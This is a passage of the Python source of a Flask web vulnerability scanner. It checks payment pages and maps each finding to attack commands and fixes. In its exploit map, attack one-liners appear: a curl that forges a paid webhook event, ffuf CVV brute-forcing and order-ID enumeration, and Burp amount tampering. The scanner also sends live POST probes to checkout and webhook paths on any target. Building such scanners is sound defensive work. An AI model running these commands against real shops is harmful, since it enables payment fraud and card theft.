        "fix": "Strict CSP on payment pages:<pre>Content-Security-Policy: default-src 'self'; script-src 'self' https://js.stripe.com</pre>"
    },
    "PAY-MIXED_CONTENT": {
        "tools": [{"name": "Burp Suite", "cmd": "MITM → replace HTTP-loaded payment script with skimmer"}],
        "fix": "Serve all resources on payment pages over HTTPS. Check for http:// in page source."
    },
    "PAY-INLINE_CARD": {
        "tools": [{"name": "Burp Suite", "cmd": "Burp Repeater → replay checkout POST with modified amount=0.01"}],
        "fix": "Use a PCI-DSS compliant payment processor (Stripe, Braintree). Never handle raw card data server-side."
    },
    "PAY-NO_SUBRESOURCE_INTEGRITY": {
        "tools": [{"name": "CDN compromise", "cmd": "If CDN is compromised, payment page loads malicious script without SRI blocking it (Magecart)"}],
        "fix": "Add integrity hashes to all external scripts on payment pages:<pre>&lt;script src=\"https://cdn.example.com/pay.js\"\n  integrity=\"sha384-HASH\"\n  crossorigin=\"anonymous\"&gt;&lt;/script&gt;</pre>"
    },
    "PAY-AMOUNT_TAMPER": {
        "tools": [{"name": "Burp Suite", "cmd": "Burp Intercept → modify amount=100.00 to amount=0.01 in POST body → see if server accepts"}],
        "fix": "Always compute order total server-side from stored product prices. Never trust client-submitted price:<pre># Python example\norder_total = sum(product_price(id) * qty for id,qty in cart.items())\n# NOT: total = request.form['total']</pre>"
    },
    "PAY-IDOR_ORDER": {
        "tools": [{"name": "Burp Suite", "cmd": "GET /api/orders/1234 → change to /api/orders/1235 → access other user orders"},
                  {"name": "ffuf", "cmd": "ffuf -u https://target.com/orders/FUZZ -w ids.txt -mc 200"}],
        "fix": "Authorise every order access against the authenticated user:<pre># Check ownership before returning order\nif order.user_id != current_user.id:\n    abort(403)</pre>"
    },
    "PAY-NO_RATE_LIMIT": {
        "tools": [{"name": "Burp Intruder", "cmd": "Burp Intruder → enumerate card numbers or CVV bruteforce at /checkout"},
                  {"name": "ffuf", "cmd": "ffuf -u https://target.com/checkout -X POST -d 'cvv=FUZZ' -w cvv.txt"}],
        "fix": "Rate limit payment endpoints and lock after N failures:<pre># Flask-Limiter example\n@limiter.limit('5 per minute')\ndef checkout(): ...</pre>"
    },
    "PAY-INSECURE_WEBHOOK": {
        "tools": [{"name": "curl", "cmd": "curl -X POST https://target.com/webhook/payment -d '{\"status\":\"paid\",\"amount\":0.01}'  # fake payment confirmation"}],
        "fix": "Validate webhook signatures before trusting payload:<pre># Stripe example\nstripe.Webhook.construct_event(payload, sig_header, endpoint_secret)</pre>"
    },
}


def enrich(findings: list, module_name: str) -> list:
    """Add tools, fix, module fields to every finding."""
    for f in findings:
        f["module"] = module_name
        fid = f.get("id", "")
        # exact match first
        meta = EXPLOIT_MAP.get(fid)
        # prefix match fallback
        if not meta:
            for key, val in EXPLOIT_MAP.items():
                if fid.startswith(key):
                    meta = val
                    break
        if meta:
            f.setdefault("tools", meta.get("tools", []))
            f.setdefault("fix", meta.get("fix", ""))
    return findings


# ─────────────────────────────────────────────────────────────────────────────
# PAYMENT SECURITY MODULE
# ─────────────────────────────────────────────────────────────────────────────

def check_payment(url: str) -> list:
    findings = []
    parsed = urllib.parse.urlparse(url)
    host = parsed.netloc or parsed.path

    try:
        r = requests.get(url, timeout=TIMEOUT, headers={"User-Agent": UA},
                         allow_redirects=True, verify=False)
        soup = BeautifulSoup(r.text, "html.parser")
        content = r.text
        final_url = r.url

        # 1. Payment page served over HTTP
        if final_url.startswith("http://"):
            findings.append({"id": "PAY-NO_HTTPS", "name": "Payment Page Not Over HTTPS",
                "severity": "CRITICAL", "status": "VULNERABLE",
                "detail": "Payment data transmitted over unencrypted HTTP — full exposure to MITM.",
                "evidence": f"Final URL: {final_url}"})

        # 2. Card data in URL parameters (GET forms)
        forms = soup.find_all("form")
        for i, form in enumerate(forms):
            action = form.get("action", "").lower()
            method = form.get("method", "get").lower()
            inputs = form.find_all("input")
            input_names = [inp.get("name", "").lower() for inp in inputs]
            input_placeholders = [inp.get("placeholder", "").lower() for inp in inputs]
            all_text = " ".join(input_names + input_placeholders)
            is_payment_form = any(kw in all_text for kw in
                ["card", "credit", "debit", "cvv", "cvc", "expir", "pan", "visa", "mastercard", "amex"])
            if is_payment_form:
                if method == "get":
                    findings.append({"id": "PAY-CARD_IN_PARAMS", "name": "Card Data Submitted via GET",
                        "severity": "CRITICAL", "status": "VULNERABLE",
                        "detail": "Payment form uses GET method — card data visible in URL and server logs.",
                        "evidence": f"Form action={action}"})
                else:
                    findings.append({"id": "PAY-FORM_POST_OK", "name": "Payment Form Uses POST",
                        "severity": "INFO", "status": "PASS",
                        "detail": "Payment form correctly uses POST method.", "evidence": ""})

                # Check for inline card handling (not using iframe/hosted fields)
                has_iframe = bool(soup.find("iframe"))
                script_srcs = [s.get("src","") for s in soup.find_all("script") if s.get("src")]
                uses_hosted = any(any(p in s for p in ["stripe.com","braintree","paypal",
                    "square","adyen","checkout.com","klarna","pay.google","applepay"])
                    for s in script_srcs)
                if not has_iframe and not uses_hosted:
                    findings.append({"id": "PAY-INLINE_CARD", "name": "Possible Inline Card Data Handling",
                        "severity": "HIGH", "status": "VULNERABLE",
                        "detail": "Payment form does not appear to use a hosted payment iframe or recognised PSP SDK. Raw card data may be handled server-side.",
                        "evidence": f"No Stripe/Braintree/PayPal scripts or iframes found on payment form page"})
                else:
                    findings.append({"id": "PAY-HOSTED_FIELDS_OK", "name": "Hosted Payment Fields Detected",
                        "severity": "INFO", "status": "PASS",
                        "detail": f"Page uses hosted payment integration.", "evidence": f"Scripts: {[s for s in script_srcs if any(p in s for p in ['stripe','braintree','paypal','square','adyen'])]}"})

        # 3. Mixed content on page (HTTP resources on HTTPS page)
        if final_url.startswith("https://"):
            http_resources = re.findall(r'(?:src|href|action)=["\']http://[^"\']+["\']', content)
            if http_resources:
                findings.append({"id": "PAY-MIXED_CONTENT", "name": "Mixed Content on Payment Page",
                    "severity": "HIGH", "status": "VULNERABLE",
                    "detail": "HTTPS page loads HTTP resources — script injection vector for card skimming.",
                    "evidence": str(http_resources[:3])})

        # 4. CSP on payment page
        csp = r.headers.get("content-security-policy", "")
        if not csp:
            findings.append({"id": "PAY-NO_CSP_PAY", "name": "No CSP on Payment Page (Magecart Risk)",
                "severity": "HIGH", "status": "VULNERABLE",
                "detail": "Without CSP, injected scripts can skim card data in real time (Magecart-style attacks).",
                "evidence": "Content-Security-Policy: (absent)"})

        # 5. Subresource Integrity on external scripts
        external_scripts = [s for s in soup.find_all("script") if s.get("src","").startswith("http")]
        sri_missing = [s.get("src") for s in external_scripts if not s.get("integrity")]
        if sri_missing:
            findings.append({"id": "PAY-NO_SUBRESOURCE_INTEGRITY", "name": "External Scripts Without SRI",
                "severity": "HIGH", "status": "VULNERABLE",
                "detail": "External scripts lack integrity hashes — supply chain compromise undetectable.",
                "evidence": str(sri_missing[:3])})

        # 6. Amount tampering probe (heuristic)
        pay_paths = ["/checkout", "/payment", "/pay", "/order", "/cart/checkout",
                     "/api/checkout", "/api/payment", "/api/order"]
        for path in pay_paths:
            test_url = url.rstrip("/") + path
            try:
                resp = requests.get(test_url, timeout=4, headers={"User-Agent": UA},
                                    allow_redirects=False, verify=False)
                if resp.status_code == 200:
                    findings.append({"id": "PAY-AMOUNT_TAMPER", "name": f"Checkout Endpoint Found: {path}",
                        "severity": "MEDIUM", "status": "VULNERABLE",
                        "detail": f"Checkout endpoint reachable at {path}. Verify server-side price validation — client-submitted amounts are a common tampering vector.",
                        "evidence": f"HTTP {resp.status_code} at {test_url}"})
                    break
            except:
                pass

        # 7. Webhook endpoints
        webhook_paths = ["/webhook", "/webhooks", "/webhook/payment", "/api/webhook",
                         "/payment/webhook", "/stripe/webhook", "/paypal/ipn"]
        for path in webhook_paths:
            test_url = url.rstrip("/") + path
            try:
                resp = requests.post(test_url, json={"event": "payment.succeeded", "amount": 0.01},
                                     timeout=4, headers={"User-Agent": UA}, verify=False)
                if resp.status_code not in [404, 405, 410]:
                    findings.append({"id": "PAY-INSECURE_WEBHOOK", "name": f"Payment Webhook Endpoint: {path}",
                        "severity": "HIGH", "status": "VULNERABLE",
                        "detail": "Webhook endpoint responds to unsigned POST — fake payment events may be accepted without signature verification.",
                        "evidence": f"HTTP {resp.status_code} to unsigned POST at {path}"})
                    break
            except:
                pass

        # 8. Order IDOR probe
        order_paths = ["/orders/1", "/api/orders/1", "/order/1", "/invoice/1",
                       "/transaction/1", "/api/transaction/1"]
        for path in order_paths:
            test_url = url.rstrip("/") + path
            try:
                resp = requests.get(test_url, timeout=4, headers={"User-Agent": UA},
                                    allow_redirects=False, verify=False)
                if resp.status_code == 200:
                    findings.append({"id": "PAY-IDOR_ORDER", "name": f"Order/Transaction IDOR Probe: {path}",
                        "severity": "HIGH", "status": "VULNERABLE",
                        "detail": "Order or transaction endpoint returns HTTP 200 without authentication — test manually for IDOR (access other users' orders by ID enumeration).",
                        "evidence": f"HTTP {resp.status_code} at {test_url} (unauthenticated)"})
                    break
            except:
                pass

        # 9. Rate limiting on payment endpoints
        limit_paths = ["/checkout", "/payment", "/pay", "/api/payment"]
        for path in limit_paths:
            test_url = url.rstrip("/") + path
            statuses = []
            try:
                for _ in range(6):
                    resp = requests.post(test_url, json={"test": 1}, timeout=3,
                                         headers={"User-Agent": UA}, verify=False)
                    statuses.append(resp.status_code)
                if 429 not in statuses:
                    findings.append({"id": "PAY-NO_RATE_LIMIT", "name": f"No Rate Limiting on Payment Endpoint: {path}",
                        "severity": "MEDIUM", "status": "VULNERABLE",
                        "detail": "6 rapid requests returned no 429 — endpoint may allow bruteforce of card numbers or CVV values.",
                        "evidence": f"Status codes: {statuses}"})
                else:
                    findings.append({"id": "PAY-RATE_LIMIT_OK", "name": f"Rate Limiting Active: {path}",
                        "severity": "INFO", "status": "PASS",
                        "detail": "429 response seen — rate limiting in place.", "evidence": f"Statuses: {statuses}"})
                break
            except:
                pass

    except Exception as e:
        findings.append({"id": "PAY-ERROR", "name": "Payment Check Error",
            "severity": "INFO", "status": "ERROR", "detail": str(e), "evidence": ""})

    return findings


def run_scan(url: str, q: queue.Queue):
    parsed = urllib.parse.urlparse(url)
    if not parsed.scheme:
        url = "https://" + url
        parsed = urllib.parse.urlparse(url)
    host = parsed.netloc or parsed.path

    checks = [
        ("Security Headers",    lambda: check_headers(url)),
        ("SSL/TLS",             lambda: check_ssl(host)),
        ("DNS Security",        lambda: check_dns(host)),
        ("Sensitive Paths",     lambda: check_common_paths(url.rstrip("/"))),
        ("Redirects",           lambda: check_redirects(url)),
        ("Cookie Security",     lambda: check_cookies(url)),
        ("Form Security",       lambda: check_forms(url)),
        ("CORS Policy",         lambda: check_cors(url)),
        ("Open Ports",          lambda: check_port_common(host)),
        ("Payment Security",    lambda: check_payment(url)),
    ]

    all_findings = []
    for name, fn in checks:
        q.put({"type": "progress", "module": name, "status": "running"})
        try:
            results = fn()
            results = enrich(results, name)
            all_findings.extend(results)
            q.put({"type": "progress", "module": name, "status": "done",
                   "count": len([r for r in results if r["status"] == "VULNERABLE"])})
        except Exception as e:
            q.put({"type": "progress", "module": name, "status": "error", "error": str(e)})

    # Summary
    sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
    all_findings.sort(key=lambda x: sev_order.get(x["severity"], 5))
    counts = {s: len([f for f in all_findings if f["severity"] == s and f["status"] == "VULNERABLE"])
              for s in ["CRITICAL", "HIGH", "MEDIUM", "LOW"]}
    score = max(0, 100 - counts["CRITICAL"]*20 - counts["HIGH"]*10 - counts["MEDIUM"]*5 - counts["LOW"]*2)

    q.put({"type": "done", "findings": all_findings, "summary": counts, "score": score, "target": url})


# ─────────────────────────────────────────────────────────────────────────────
# API ENDPOINTS
# ─────────────────────────────────────────────────────────────────────────────

@app.route("/")
def index():
    return send_from_directory(BASE_DIR, "index.html")

@app.route("/api/scan", methods=["POST"])
def api_scan():
    data = request.get_json()
    url = data.get("url", "").strip()
    if not url:
        return jsonify({"error": "No URL provided"}), 400

    q = queue.Queue()

    def stream():
        t = threading.Thread(target=run_scan, args=(url, q), daemon=True)
        t.start()
        while True:
            try:
                msg = q.get(timeout=60)
                yield f"data: {json.dumps(msg)}\n\n"
                if msg.get("type") == "done":
                    break
            except queue.Empty:
                yield f"data: {json.dumps({'type':'error','message':'Scan timeout'})}\n\n"
                break

    return Response(stream(), mimetype="text/event-stream",
                    headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


@app.route("/api/ai/remediation", methods=["POST"])
def api_ai_remediation():
    """Generate evidence-grounded remediation, falling back to the other configured provider."""
    data = request.get_json(silent=True) or {}
    finding = {}
    for key in ("id", "name", "severity", "module", "detail", "evidence"):
        value = data.get(key, "")
        if not isinstance(value, str):
            return jsonify({"error": "Invalid finding data"}), 400
        finding[key] = value[:2000]
    if not finding["name"] or not finding["detail"]:
        return jsonify({"error": "Finding name and detail are required"}), 400

    primary = os.environ.get("AI_PROVIDER", "gemini").strip().lower()
    if primary not in ("gemini", "openai"):
        return jsonify({"error": "AI_PROVIDER must be 'gemini' or 'openai'."}), 400
    providers = [primary, "openai" if primary == "gemini" else "gemini"]
    try:
        timeout = min(max(int(os.environ.get("AI_TIMEOUT", "25")), 5), 60)
    except ValueError:
        timeout = 25

    prompt = (
        "You are a defensive application security engineer. Use only supplied evidence; "
        "do not claim an exploit was confirmed unless evidence says so. Give practical remediation "
        "steps, safe configuration examples where useful, verification steps, and cautions. "
        "Keep the answer concise.\n\n"
        f"Finding ID: {finding['id']}\nName: {finding['name']}\nSeverity: {finding['severity']}\n"
        f"Module: {finding['module']}\nDetail: {finding['detail']}\nEvidence: {finding['evidence']}"
    )
    errors = []
    for provider in providers:
        try:
            if provider == "gemini":
                api_key = os.environ.get("GEMINI_API_KEY", "").strip()
                if not api_key:
                    errors.append("Gemini key is not configured")
                    continue
                model = os.environ.get("GEMINI_MODEL", "gemini-2.0-flash")
                response = requests.post(
                    f"https://generativelanguage.googleapis.com/v1beta/models/{model}:generateContent",
                    headers={"x-goog-api-key": api_key, "Content-Type": "application/json"},
                    json={"contents": [{"parts": [{"text": prompt}]}],
                          "generationConfig": {"temperature": 0.2, "maxOutputTokens": 1200}},
                    timeout=timeout)
                response.raise_for_status()
                result = response.json()["candidates"][0]["content"]["parts"][0]["text"]
            else:
                api_key = os.environ.get("OPENAI_API_KEY", "").strip()
                if not api_key:
                    errors.append("OpenAI key is not configured")
                    continue
                model = os.environ.get("OPENAI_MODEL", "gpt-4o-mini")
                response = requests.post(
                    "https://api.openai.com/v1/chat/completions",
                    headers={"Authorization": f"Bearer {api_key}", "Content-Type": "application/json"},
                    json={"model": model, "messages": [
                        {"role": "system", "content": "Provide careful, evidence-based defensive security remediation."},
                        {"role": "user", "content": prompt}], "temperature": 0.2},
                    timeout=timeout)
                response.raise_for_status()
                result = response.json()["choices"][0]["message"]["content"]

            if isinstance(result, str) and result.strip():
                return jsonify({"provider": provider, "remediation": result.strip()})
            errors.append(f"{provider} returned an empty response")
        except requests.Timeout:
            errors.append(f"{provider} timed out")
        except requests.HTTPError as exc:
            status = exc.response.status_code if exc.response is not None else 502
            errors.append(f"{provider} returned HTTP {status}")
        except (KeyError, IndexError, TypeError, ValueError):
            errors.append(f"{provider} returned an unexpected response")
        except requests.RequestException:
            errors.append(f"Could not connect to {provider}")

    return jsonify({"error": "AI providers unavailable: " + "; ".join(errors)}), 503

@app.route("/health")
def health():
    return jsonify({"status": "ok", "time": datetime.now().isoformat()})

if __name__ == "__main__":
    import urllib3
    urllib3.disable_warnings()
    port = int(os.environ.get('PORT', 5000))
    print(f"VulnScanner running on port {port}")
    print("Install deps: pip install flask flask-cors requests dnspython beautifulsoup4 cryptography")
    app.run(host="0.0.0.0", port=5000, debug=False, threaded=True)
